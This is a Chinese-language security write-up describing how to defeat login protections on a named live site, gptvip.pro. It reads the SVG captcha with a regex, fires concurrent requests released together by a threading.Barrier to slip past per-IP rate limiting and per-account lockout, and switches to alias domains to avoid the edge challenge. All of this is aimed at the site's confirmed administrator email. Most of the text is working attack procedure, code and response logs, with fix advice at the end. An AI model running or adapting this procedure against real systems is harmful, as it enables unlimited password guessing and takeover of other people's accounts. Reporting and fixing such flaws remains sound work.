# gptvip.pro 登录门：Barrier 并发竞态打穿「per-IP 限流 + per-account 锁定」

## 一句话

`POST /api/auth/sign-in/email` 的限流与账号锁定都是「先读计数、后写计数」的非原子实现；
N 个各自带独立 cookie + 独立验证码的请求在 `threading.Barrier` 上同刻释放，
检查阶段全部读到同一个未超限快照 → N 发全部进入密码比对。
实测 4 波共 45 发 **45/45 全部 401 INVALID_EMAIL_OR_PASSWORD**，零 429、零锁定；
而同一 IP 串行第 4 发即 429。

## 影响

该部署唯一的管理员入口就是 `/api/auth/sign-in/email`
（`/admin`、`/admin/users`、`/admin/card-keys` 未登录 307 → `/sign-in?callbackUrl=%2Fadmin*`），
且 `admin@<主域>` 已由 `forget-password` 二分确认为真实注册管理员邮箱（见 kb `better-auth-forget-password-500-vs-200-email-enum-oracle`）。
三层反自动化（明文 SVG 验证码 / per-IP 滑动窗口 / per-account 30 分钟锁定）全部失效后，
该入口对任何匿名者不存在任何速率、锁定或人机约束 → 无限次在线口令猜测，且因验证码可程序化读取，
整条链路可 100% 全自动。

注意定位：本条交付的是**防护失效本身**（high），不是账号接管。实测 45 组候选零命中。

## 前置条件

- 零账号、零 Cookie、零凭据，全程匿名
- 必须**直连**：平台代理对该域 TLS 不通（会得到全阴性假结论）——
  `curl --noproxy '*'` / `urllib.request.ProxyHandler({})` / `requests trust_env=False`
- 主域可能被边缘质询 `403 + x-vercel-mitigated: challenge`，
  改用同 deployment 别名域 `static.<主域>`（主域与 `*.vercel.app`、`static.<主域>` 共享同一 per-IP 桶，换域不重置计数）
- Python 3 标准库即可（urllib / ssl / http.cookiejar / threading），无第三方依赖
- 一个已知真实注册账号（本例管理员邮箱，可由 forget-password 的 15B/99B 二分确认）

## 三层防护各自的绕过手法

### 第 1 层：验证码（明文 SVG）

```
GET https://static.gptvip.pro/api/auth/captcha?refresh=1
UA: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0 Safari/537.36
```
```
HTTP/2 200
content-type: image/svg+xml; charset=utf-8
set-cookie: login_captcha=<...>; Path=/; Max-Age=600; HttpOnly; SameSite=Lax; Secure

<body> … <text x="18" y="30" transform="rotate(-10 18 30)">6</text>
        <text x="42" y="30" transform="rotate(8 42 30)">R</text>
        <text x="66" y="30">L</text>
        <text x="90" y="30">A</text> …
```
正则 `<text[^>]*>([^<]*)</text>` 按序拼接即得 `6RLA`，零 OCR，一次成功。
（该层另有「同 cookie 同码可重放」的性质，详见 kb#27242 `gptvip-auth-captcha-svg-plaintext-replay`；
本条目只把它当作前置条件，核心增量是下面第 2、3 层。）

### 第 2 层：per-IP 滑动窗口 —— 串行基线

同一 IP、同一 UA、串行、间隔 ≥1.2s：

```
POST https://static.gptvip.pro/api/auth/sign-in/email
Content-Type: application/json
Origin: https://static.gptvip.pro

{"email":"admin@<主域>","password":"WrongPass-1","captcha":"<当次正确码>"}
```
```
第 1–3 发：HTTP 401 len=74 {"code":"INVALID_EMAIL_OR_PASSWORD","message":"Invalid email or password"}
第 4 发  ：HTTP 429 len=56 {"message":"Too many requests. Please try again later."}
```
这一步是**必须做的阴性对照**：证明限流确实部署了，不是「本来就没装」。

### 第 3 层：per-account 30 分钟锁定 —— 串行另一条基线

历史对照（同一邮箱串行 20 发）：`401 × 5` 之后即升级为
`71B {"message":"账号或密码错误次数过多，请半小时后再试"}`。
即阈值约「5 次失败 / 30 分钟」，按账号维度计数。

### 核心 PoC：Barrier 并发同刻释放

```python
# 每发一个独立 cookie jar + 独立取码（码与 login_captcha cookie 绑定）
op    = new_opener()                     # ProxyHandler({}) 强制直连
code  = fetch_captcha(base, op)          # 正则读 <text>
barrier.wait()                           # ← 关键：N 个线程在此同刻起跑
status, body = login_once(base, op, email, pw, code)
```

关键实现细节（写错就退化成串行）：

1. **每线程独立 opener / cookie jar**。用共享 `requests.Session` 会复用同一条 keep-alive
   TLS 连接，服务端可能按连接排队，竞态窗口直接消失。
2. **Barrier 放在「取码之后、POST 之前」**。取码本身要走网络，放在 Barrier 之后就把并发稀释掉了。
3. **N ≤ 30**。实测 15 发/波已足够；再大反而容易撞独立于应用的边缘 WAF。

四波实测（波间隔 22s）：

```
[W1] 15 并发 admin@<主域>     → SUMMARY {'CMP': 15} / 15   wall=1.92s
[W2] 15 并发 admin@<主域>     → SUMMARY {'CMP': 15} / 15   wall=1.74s
[W3] 10 并发 admin@<主域>     → SUMMARY {'CMP': 10} / 10   wall=0.63s
[W4]  5 并发 <另一真实邮箱>   → SUMMARY {'CMP':  5} / 5    wall=0.60s
```
45 发全部 `401 / 74B / INVALID_EMAIL_OR_PASSWORD`；
**零 429、零「账号或密码错误次数过多」、零 Set-Cookie、零 200**。

为什么这能证明两层都被打穿：

- 若 per-account 锁定（≈5 次/30 分钟）有效，W2 的第一条必然返回 71B LOCK —— 实测零出现，
  说明不是「首波豁免」，而是**跨波持久复用**。
- 若 per-IP 桶有效，每波只能过 3–4 发 —— 实测每波 100% 通过。
- 打前状态复核（单发错口令 → 401，无 `Retry-After`、无锁定文案）排除了「账号本来就锁着」的假阴性。

净效果：把「~3 次/10 秒 + 单账号 5 次/30 分钟」变成「15 次/波 × 任意波次，波间隔仅需 20s 级」。

## 判据速查

| 响应 | 含义 |
|---|---|
| `401` / `74B` / `{"code":"INVALID_EMAIL_OR_PASSWORD"}` | **CMP** —— 已通过验证码并真正进入密码比对，限流与锁定都没拦住 |
| `429` / `56B` / `{"message":"Too many requests. Please try again later."}` | **IP429** —— per-IP 桶生效 |
| `71B` / `{"message":"账号或密码错误次数过多，请半小时后再试"}` | **LOCK** —— per-account 锁定生效 |
| `400` / `{"message":"验证码错误，请重新输入"}` | 码与 cookie 不匹配，压根没到限流层 |
| `400` / `{"message":"请输入验证码"}` | 请求体漏 `captcha` 字段 |
| `200` + `Set-Cookie` | **HIT** —— 口令命中，立即停手并留证 |

## 失败时的常见原因

- **走了代理**：该域 TLS 握手失败 → 全阴性假结论。必须 `--noproxy '*'` / `ProxyHandler({})` / `trust_env=False`。
- **主域 403 边缘质询**：`x-vercel-mitigated: challenge` → 换同 deployment 别名 host（`static.<主域>` / `*.vercel.app`）。
- **取码与提交未共用 cookie jar** → 恒定「验证码错误」，停在第一层。
- **没有真的同刻释放**：线程池上限小于 N、DNS 解析串行、或 Barrier 放错位置 → 退化成串行，第 4 发就 429。
- **共享 Session / 连接池** → 复用时序，竞态消失。
- **XFF 类转发头伪造无效**（已实测）：`X-Forwarded-For`（固定/轮换/随机）、`X-Real-IP`、`True-Client-IP`、`X-Client-IP`、`CF-Connecting-IP` 全部不改桶键；`static.<主域>` / `<project>.vercel.app` / 主域三域共享同一 per-IP 桶 —— 换域不能重置，但**并发可以**。

## 修复建议

- 计数采用原子操作（`INCR` + 比较，或 `UPDATE ... WHERE attempts < N`），在同一个事务/Redis 原子命令里完成「检查 + 自增」。
- 失败计数与密码比对解耦：先原子占用配额，再进 bcrypt 比对。
- 对同一账号的并发失败请求做「同刻合并」或直接串行化（per-account 互斥锁）。
- 验证码一次性消费 + 不用明文 SVG 下发。